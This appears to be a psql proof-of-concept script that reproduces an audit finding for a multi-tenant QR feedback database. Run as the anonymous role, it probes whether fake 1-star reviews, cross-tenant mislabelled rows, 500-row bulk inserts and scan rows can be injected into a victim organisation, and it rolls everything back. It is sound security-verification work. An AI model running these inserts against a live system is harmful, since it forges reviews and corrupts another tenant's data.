-- Reproduces finding C1. Runs inside a transaction and rolls back. Local/staging database ONLY, never production.
\set QUIET on
begin;
insert into organizations (id, name, slug, short_code) values
  ('a1000000-0000-0000-0000-000000000001','Attacker Co','attacker','AT'),
  ('b1000000-0000-0000-0000-000000000001','Victim Cafe','victim','VC');
insert into outlets (id, organization_id, name, short_code) values
  ('a2000000-0000-0000-0000-000000000001','a1000000-0000-0000-0000-000000000001','A1','A1'),
  ('b2000000-0000-0000-0000-000000000001','b1000000-0000-0000-0000-000000000001','B1','B1');
insert into qr_campaigns (id, organization_id, outlet_id, name, public_id, reference_code, type) values
  ('a4000000-0000-0000-0000-000000000001','a1000000-0000-0000-0000-000000000001','a2000000-0000-0000-0000-000000000001','A','aaaaaaaaaa','RD-A','table'),
  ('b4000000-0000-0000-0000-000000000001','b1000000-0000-0000-0000-000000000001','b2000000-0000-0000-0000-000000000001','B','bbbbbbbbbb','RD-B','table');
set local role anon;
\echo PROBE 1: anon inserts 1-star feedback straight into the victim own live campaign
insert into customer_feedback (organization_id, outlet_id, campaign_id, rating, comment)
values ('b1000000-0000-0000-0000-000000000001','b2000000-0000-0000-0000-000000000001','b4000000-0000-0000-0000-000000000001',1,'fake');
\echo PROBE 2: anon uses the ATTACKER campaign but labels the row as the victim org/outlet
insert into customer_feedback (organization_id, outlet_id, campaign_id, rating, comment)
values ('b1000000-0000-0000-0000-000000000001','b2000000-0000-0000-0000-000000000001','a4000000-0000-0000-0000-000000000001',1,'cross-tenant');
\echo PROBE 3: anon inserts 500 rows in one statement
insert into customer_feedback (organization_id, outlet_id, campaign_id, rating)
select 'b1000000-0000-0000-0000-000000000001','b2000000-0000-0000-0000-000000000001','b4000000-0000-0000-0000-000000000001',1 from generate_series(1,500);
\echo PROBE 4: anon inserts a scan row
insert into qr_scans (organization_id, outlet_id, campaign_id) values ('b1000000-0000-0000-0000-000000000001','b2000000-0000-0000-0000-000000000001','b4000000-0000-0000-0000-000000000001');
reset role;
select 'cross-tenant rows (campaign of A, labelled B): ' || count(*) from customer_feedback where campaign_id='a4000000-0000-0000-0000-000000000001' and organization_id='b1000000-0000-0000-0000-000000000001';
select 'scan rows for B: ' || count(*) from qr_scans where organization_id='b1000000-0000-0000-0000-000000000001';
select 'victim feedback rows now: ' || count(*) from customer_feedback where organization_id='b1000000-0000-0000-0000-000000000001';
rollback;
